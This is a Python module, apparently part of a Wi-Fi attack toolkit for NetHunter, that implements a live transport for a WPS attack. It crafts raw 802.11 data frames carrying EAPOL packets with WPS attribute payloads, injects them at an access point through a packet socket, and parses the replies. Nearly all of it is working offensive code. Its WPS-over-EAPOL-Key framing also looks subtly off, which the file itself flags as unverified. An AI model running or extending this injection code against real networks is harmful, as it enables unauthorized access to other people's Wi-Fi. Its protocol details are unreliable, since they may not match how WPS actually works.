"""Live EAPOL transport for the WPS attack — EXPERIMENTAL, hardware-verified.

This is the Phase-2 spike. The deterministic frame builder
(:func:`build_eapol_data_frame`) is unit-tested; :class:`LiveTransport`'s
on-air behavior (association, injection quirks, timing, reply parsing) is
driver-dependent on NetHunter and is validated manually on real hardware,
not in CI. Until that validation passes, callers must treat a run as
unverified.

The transport carries WSC attribute buffers: ``send`` wraps a buffer in a
WPS vendor IE inside an EAPOL-Key data frame and injects it; ``recv`` reads
frames and extracts the WPS IE's WSC attributes back out.
"""

from __future__ import annotations

import struct

from ..rawsock import packet_socket
from . import messages

# 802.11 data frame, EAPOL over LLC/SNAP.
_FC_DATA = 0x08
_LLC_SNAP_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"
_EAPOL_VERSION = 0x02
_EAPOL_TYPE_START = 0x01
_EAPOL_TYPE_KEY = 0x03
_WPS_VENDOR_IE = 221
_WPS_OUI_TYPE = b"\x00\x50\xf2\x04"  # WFA OUI + WPS type


def build_eapol_data_frame(
    dest: bytes, src: bytes, eapol_type: int, body: bytes, flags: int = 0x00
) -> bytes:
    """Build an 802.11 data frame carrying one EAPOL packet.

    Layout: MAC header(24) || LLC/SNAP+EAPOL ethertype(8) || EAPOL header(4)
    || body. Addr1/Addr3 = BSSID (*dest*), Addr2 = *src*. *flags* is the
    frame-control flags byte (use 0x01 ToDS for station->AP uplink). No
    radiotap here; the injector prepends one.
    """
    mac_header = (
        bytes([_FC_DATA, flags])  # Frame Control: data + flags
        + b"\x00\x00"  # Duration
        + dest  # Addr1 (BSSID)
        + src  # Addr2 (source)
        + dest  # Addr3 (BSSID)
        + b"\x00\x00"  # Sequence Control
    )
    eapol = (
        bytes([_EAPOL_VERSION, eapol_type])
        + struct.pack("!H", len(body))
        + body
    )
    return mac_header + _LLC_SNAP_EAPOL + eapol


def wps_ie(attr_buf: bytes) -> bytes:
    """Wrap a WSC attribute buffer in a WPS vendor-specific IE (element 221)."""
    body = _WPS_OUI_TYPE + attr_buf
    return bytes([_WPS_VENDOR_IE, len(body) & 0xFF]) + body


def extract_wps_attrs(frame: bytes) -> bytes | None:
    """Best-effort: pull the WSC attribute buffer out of a received frame.

    Scans for the WPS vendor IE (221 / OUI 00:50:f2:04). Returns the WSC
    attribute bytes, or None if no WPS IE is present. Experimental — real
    captures carry radiotap + driver-specific headers this does not model.
    """
    marker = bytes([_WPS_VENDOR_IE])
    idx = frame.find(marker)
    while idx != -1 and idx + 2 <= len(frame):
        length = frame[idx + 1]
        body = frame[idx + 2 : idx + 2 + length]
        if body[:4] == _WPS_OUI_TYPE:
            return body[4:]
        idx = frame.find(marker, idx + 1)
    return None


class LiveTransport:
    """EXPERIMENTAL on-air transport. Implements wps.attack.Transport.

    Hardware-verified only — see module docstring. On-air correctness is a
    Phase-2 deliverable confirmed on a NetHunter device, not by CI.
    """

    def __init__(self, iface: str, bssid: bytes, src_mac: bytes) -> None:
        self.iface = iface
        self.bssid = bssid
        self.src_mac = src_mac
        self._radiotap = b"\x00\x00\x08\x00\x00\x00\x00\x00"

    def send(self, frame: bytes) -> None:
        if frame == b"":
            payload = build_eapol_data_frame(
                self.bssid, self.src_mac, _EAPOL_TYPE_START, b""
            )
        else:
            payload = build_eapol_data_frame(
                self.bssid, self.src_mac, _EAPOL_TYPE_KEY, wps_ie(frame)
            )
        with packet_socket(self.iface) as sock:
            sock.sendall(self._radiotap + payload)

    def recv(self, timeout: float) -> bytes | None:
        import select

        with packet_socket(self.iface) as sock:
            ready, _, _ = select.select([sock], [], [], timeout)
            if not ready:
                return None
            raw = sock.recv(4096)
        attrs = extract_wps_attrs(raw)
        if attrs is None:
            return None
        try:
            messages.decode_attrs(attrs)
        except messages.WPSProtocolError:
            return None
        return attrs
